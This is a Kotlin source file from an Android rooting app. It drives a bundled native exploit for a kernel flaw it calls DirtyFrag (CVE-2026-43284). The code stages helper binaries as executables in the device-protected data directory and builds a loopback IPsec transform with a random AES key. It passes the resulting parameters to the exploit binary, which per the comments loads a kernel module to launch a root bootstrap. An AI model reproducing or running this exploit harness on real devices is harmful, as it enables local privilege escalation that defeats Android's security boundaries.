package com.sukisu.nova.ui.screen.install

import android.content.Context
import android.net.IpSecAlgorithm
import android.net.IpSecManager
import android.net.IpSecTransform
import android.os.Build
import java.io.BufferedReader
import java.io.File
import java.io.FileInputStream
import java.io.FileOutputStream
import java.io.IOException
import java.io.InputStreamReader
import java.net.DatagramSocket
import java.net.InetAddress
import java.security.SecureRandom

/**
 * Runs the DirtyFrag (CVE-2026-43284) exploit that is bundled in this APK's
 * native library directory. The native exploit loads dfroot.ko, which launches
 * bootstrap from the device-protected data dir, and bootstrap late-loads the
 * bundled libksud.so (`ksud late-load --package-name <this package>`).
 */
internal object DirtyFragRunner {
    private const val NATIVE_BIN = "libdfroot.so"
    private const val PREFS_NAME = "dfroot"
    private const val PREF_SU_MANAGER = "su_manager"
    private const val PREF_DISABLE_MODULES = "disable_modules"
    private const val PREF_SOFT_REBOOT = "soft_reboot"
    private const val HOOK_NODE = "/dev/df"

    /** Staged name patched into the bundled dfroot*.ko files. Keep in sync with those blobs. */
    private const val STAGED_BOOTSTRAP = "x"

    fun run(context: Context, packageName: String, onLog: (String) -> Unit): Int {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.P) {
            onLog("IpSecManager requires Android 9+\n")
            return 2
        }
        if (File(HOOK_NODE).exists()) {
            onLog("/dev/df exists: the hook already fired on this boot; reboot and run once.\n")
            return 2
        }
        val nativeDir = File(context.applicationInfo.nativeLibraryDir)
        val bin = File(nativeDir, NATIVE_BIN)
        if (!bin.exists()) {
            onLog("$bin not found\n")
            return 2
        }

        // The bundled kernel modules exec bootstrap from /data/user_de/0/com.sukisu.nova/x,
        // so stage into the device-protected data dir rather than the credential-encrypted one.
        val deCtx = context.createDeviceProtectedStorageContext()
        val deRoot = deCtx.filesDir.parentFile ?: throw IOException("no device-protected data dir")
        stageBin(File(nativeDir, "libksud.so"), File(deRoot, "ksud"), onLog)
        stageBin(File(nativeDir, "libbootstrap.so"), File(deRoot, STAGED_BOOTSTRAP), onLog)

        val prefsOk = deCtx.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE).edit()
            .putString(PREF_SU_MANAGER, packageName)
            .putBoolean(PREF_SOFT_REBOOT, false)
            .putBoolean(PREF_DISABLE_MODULES, false)
            .commit()
        if (!prefsOk) {
            onLog("failed to write $PREFS_NAME preferences\n")
            return 2
        }

        val ipsec = context.getSystemService(Context.IPSEC_SERVICE) as? IpSecManager
            ?: throw IllegalStateException("IpSecManager unavailable")
        val encapSock = ipsec.openUdpEncapsulationSocket()
        try {
            val loopback = InetAddress.getByName("127.0.0.1")
            val spi = ipsec.allocateSecurityParameterIndex(loopback)
            try {
                val aesKey = ByteArray(32).also { SecureRandom().nextBytes(it) }
                val senderSock = DatagramSocket()
                val senderPort = senderSock.localPort
                senderSock.close()

                val transform = IpSecTransform.Builder(context)
                    .setEncryption(IpSecAlgorithm(IpSecAlgorithm.CRYPT_AES_CBC, aesKey))
                    .setIpv4Encapsulation(encapSock, senderPort)
                    .buildTransportModeTransform(loopback, spi)
                try {
                    return runBinary(
                        bin,
                        onLog,
                        encapPort = encapSock.port,
                        spi = spi.spi,
                        aesKey = aesKey,
                        senderPort = senderPort,
                    )
                } finally {
                    transform.close()
                }
            } finally {
                spi.close()
            }
        } finally {
            encapSock.close()
        }
    }

    private fun stageBin(src: File, dest: File, onLog: (String) -> Unit) {
        if (!src.exists()) throw IOException("$src not found")
        FileInputStream(src).use { input ->
            FileOutputStream(dest).use { output -> input.copyTo(output) }
        }
        if (!dest.setExecutable(true, false)) {
            throw IOException("setExecutable failed: ${dest.absolutePath}")
        }
        onLog("staged ${src.name} -> ${dest.absolutePath}\n")
    }

    private fun runBinary(
        bin: File,
        onLog: (String) -> Unit,
        encapPort: Int,
        spi: Int,
        aesKey: ByteArray,
        senderPort: Int,
    ): Int {
        val cmd = listOf(
            bin.absolutePath,
            "--encap-port", encapPort.toString(),
            "--sender-port", senderPort.toString(),
            "--spi", Integer.toUnsignedString(spi),
            "--aes-key", hex(aesKey),
        )
        val process = ProcessBuilder(cmd).redirectErrorStream(true).start()
        BufferedReader(InputStreamReader(process.inputStream)).use { reader ->
            while (true) {
                val line = reader.readLine() ?: break
                onLog(line + "\n")
            }
        }
        return process.waitFor()
    }

    private fun hex(bytes: ByteArray): String = buildString(bytes.size * 2) {
        for (b in bytes) append(String.format("%02x", b))
    }
}
